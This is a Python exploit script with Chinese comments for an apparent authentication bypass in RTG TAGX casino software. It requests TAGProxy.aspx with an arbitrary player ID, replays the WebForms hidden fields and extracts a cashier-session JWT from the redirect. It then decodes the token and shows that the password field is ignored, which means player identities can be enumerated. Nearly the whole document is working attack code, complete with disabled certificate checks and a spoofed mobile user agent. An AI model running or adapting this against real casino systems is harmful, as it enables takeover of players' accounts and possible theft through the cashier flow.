#!/usr/bin/env python3
# RTG TAGX TAGProxy.aspx 未鉴权 cashier 会话 JWT 铸造 —— 两发复现 + JWT 身份解码
# 用法: python3 rtg_tagproxy_jwt.py https://<TAGX_HOST>:<PORT> <RTG_PID>
#       例: python3 rtg_tagproxy_jwt.py https://mccoreonbsecure.example.com:2100 10027441
# 依赖: requests（执行机若挂系统代理，必须走本脚本 trust_env=False 的直连）

import base64
import json
import re
import sys

import requests

PATH = "/mccoreonb/Mobile.WebSite/TAGProxy.aspx"


def b64url_decode(seg: str) -> bytes:
    seg += "=" * (-len(seg) % 4)
    return base64.urlsafe_b64decode(seg)


def decode_jwt(tok: str) -> dict:
    h, p, _ = tok.split(".")
    return {
        "header": json.loads(b64url_decode(h)),
        "payload": json.loads(b64url_decode(p)),
    }


def mint(base: str, rtg_pid: str, hashed_password: str = "00" * 32) -> str:
    s = requests.Session()
    s.trust_env = False          # 绕开系统代理，避免代理拦截页污染判定
    s.verify = False             # 现场常是自签/错配证书
    s.headers["User-Agent"] = "Mozilla/5.0 (iPhone; CPU iPhone OS 16_6 like Mac OS X) AppleWebKit/605.1.15 Mobile/15E148"

    q = {
        "RTG_PID": rtg_pid,
        "CasinoID": "1",
        "SkinID": "1",
        "HashedPassword": hashed_password,
        "Lang": "EN",
        "Action": "payout",
        "RTGLogin": "probe",
        "SessionID": "0",
    }

    # ---- step 1: GET 拿 WebForms 隐藏域 ----
    r1 = s.get(base + PATH, params=q, allow_redirects=False, timeout=20)
    print(f"[1] GET  -> {r1.status_code} {r1.headers.get('Location', '')}")
    if r1.status_code in (301, 302) and "UnhandledErrorPage" in r1.headers.get("Location", ""):
        raise SystemExit("参数契约不匹配（被送去 UnhandledErrorPage），检查 RTG_PID 等字段名/格式")

    def hidden(name):
        m = re.search(r'id="%s"[^>]*value="([^"]*)"' % name, r1.text)
        return m.group(1) if m else ""

    vs = hidden("__VIEWSTATE")
    vg = hidden("__VIEWSTATEGENERATOR")
    ev = hidden("__EVENTVALIDATION")
    print(f"    __VIEWSTATE len={len(vs)}  __EVENTVALIDATION len={len(ev)}")
    if not vs:
        raise SystemExit("页面无 __VIEWSTATE —— 不是 WebForms 页或已被风控改写")
    if "btnSubmitTAG" not in r1.text:
        print("    [!] 未看到 btnSubmitTAG，仍按空提交尝试")

    # ---- step 2: POST 回填隐藏域，签出 JWT ----
    data = {
        "__VIEWSTATE": vs,
        "__VIEWSTATEGENERATOR": vg,
        "__EVENTVALIDATION": ev,
        "btnSubmitTAG": "",
    }
    r2 = s.post(base + PATH, params=q, data=data, allow_redirects=False, timeout=20)
    loc = r2.headers.get("Location", "")
    print(f"[2] POST -> {r2.status_code} Location: {loc[:120]}")

    m = re.search(r"cashier/([A-Za-z0-9_\-]+\.[A-Za-z0-9_\-]+\.[A-Za-z0-9_\-]+)", loc)
    if not m:
        raise SystemExit("未在 Location 中拿到 JWT —— 检查是否被下游跳登录/风控")
    return m.group(1)


def main():
    base = sys.argv[1].rstrip("/")
    pid = sys.argv[2]
    tok = mint(base, pid)
    d = decode_jwt(tok)
    print("\n=== JWT header ===")
    print(json.dumps(d["header"], ensure_ascii=False))
    print("=== JWT payload ===")
    print(json.dumps(d["payload"], ensure_ascii=False, indent=2))
    ident = d["payload"].get("identity", {})
    print("\n[判据] custom_account_id =", ident.get("custom_account_id"),
          " event_id =", ident.get("event_id"))

    # 对照实验：篡改 HashedPassword 不应影响结果（该字段不参与鉴权）
    tok2 = mint(base, pid, hashed_password="")
    d2 = decode_jwt(tok2)
    print("[对照] 空 HashedPassword -> custom_account_id =",
          d2["payload"].get("identity", {}).get("custom_account_id"))
    print("提示：换一个 RTG_PID 重跑本脚本，若 custom_account_id 随之变化，即证明身份由 RTG_PID 唯一决定（可枚举）。")
    print("注意：拿到 302+JWT 只证明会话铸造面成立；下游 capi 是否接受该 JWT 需另行验证，不代表已能出款。")


if __name__ == "__main__":
    main()
